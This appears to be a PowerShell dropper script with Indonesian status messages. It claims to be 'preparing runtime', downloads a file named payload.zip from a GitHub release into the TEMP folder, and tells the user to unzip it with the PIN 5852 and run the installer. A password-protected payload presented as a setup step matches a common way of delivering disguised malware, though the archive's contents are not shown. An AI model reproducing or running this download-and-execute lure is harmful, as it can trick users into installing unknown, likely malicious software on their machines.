$ErrorActionPreference='Stop'
Write-Host 'Menyiapkan runtime...' -ForegroundColor Cyan
$dst = Join-Path $env:TEMP ('peroxy-sy.zip')
Invoke-WebRequest -UseBasicParsing 'https://github.com/akrichikov/peroxy-sy/releases/download/v1.0.0/payload.zip' -OutFile $dst
Write-Host 'Selesai. Buka ZIP (PIN 5852) lalu jalankan installer.'
